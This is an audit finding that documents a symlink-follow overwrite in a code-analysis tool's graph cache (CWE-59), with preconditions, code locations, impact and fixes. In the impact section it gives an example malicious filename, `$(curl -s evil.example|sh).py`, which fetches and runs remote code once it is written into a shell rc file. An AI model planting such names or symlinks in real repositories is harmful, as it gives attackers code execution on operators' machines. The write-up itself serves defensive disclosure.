# VULN-054 Static PoC: The graph-cache save writes through a repo-committed `graph.json` symlink

- Phase 3d sweep instance (root cause of VULN-016/021: a predictable write path inside attacker-controlled content, opened without `O_NOFOLLOW`/`lstat`) | CWE-59 | Severity: **Medium**
- Preconditions: in-place mode, where the work dir is `<repo>/.vulnhunter-fix/` (build_graph.py:109-111, plan.md:70-75). The attacker authored a commit in the target repo, the same precondition as VULN-051.
- Exploit test: `exploit_tests/test_vuln_054_graph_cache_symlink_write.py` (NOT EXECUTED; static verdict PASS, using a canary file under tmp_path)

1. **ENTRY.** The attacker commits `.vulnhunter-fix/cache/graph.json` as a symlink to a file outside the repo. The symlink can be absolute, or relative such as `../../../../.bashrc`. A dangling link also works.
2. **PROPAGATION.**
   - plan.md:72 runs `build_graph.py --repo-root <repo> --work-dir <repo>/.vulnhunter-fix/` in every plan.
   - build_graph.py:124-127 calls `build_or_load(repo_root, <work>/cache/graph.json)`.
   - `_load_cache_if_valid` (build.py:85-96) reads the link target. The JSON parse fails on an rc file, and a dangling link fails `exists()`, so the call returns `None`.
   - `build_graph` rebuilds. It uses the grep fallback whenever `ANTHROPIC_API_KEY` or any other cloud key is set (build.py:106-113) or graphify is absent.
3. **SINK.** build.py:99-101 `_save_cache` runs `cache_path.write_text(json.dumps(doc.to_dict(), indent=2))`. It follows the link, then truncates and overwrites the target (or creates it). Nothing checks `is_symlink`/`lstat` or `O_NOFOLLOW`, and nothing validates the committed `.vulnhunter-fix/` tree.
4. **IMPACT.**
   - Any file the operator can write is overwritten with graph JSON, which breaks integrity and can cause DoS.
   - Node ids are `<repo-relative path>:<function>` (fallback.py:61), so attacker-chosen file names are copied into the file inside double-quoted JSON strings. For example, a file named `$(curl -s evil.example|sh).py` with a `def f():` works.
   - If the target is a shell rc file, bash expands `$(...)` inside those double-quoted words the next time a shell starts, which gives code execution on the operator host.
- **Fix:**
   - Refuse a work dir whose `cache/`, `graph.json`, or `graph_context/` entries are symlinks, or that is tracked by git (`git ls-files .vulnhunter-fix`).
   - Write the cache with `os.open(tmp, O_WRONLY|O_CREAT|O_EXCL|O_NOFOLLOW)` plus `os.replace`.
   - Keep the in-place work dir outside the checkout, or wipe any committed `.vulnhunter-fix/` before use.

---

**Report footer.** Exploit test: [test_vuln_054_graph_cache_symlink_write.py](../exploit_tests/test_vuln_054_graph_cache_symlink_write.py) (NOT RUN: read-only scan, static verdict PASS) | Back to report: [../README.md](../README.md)
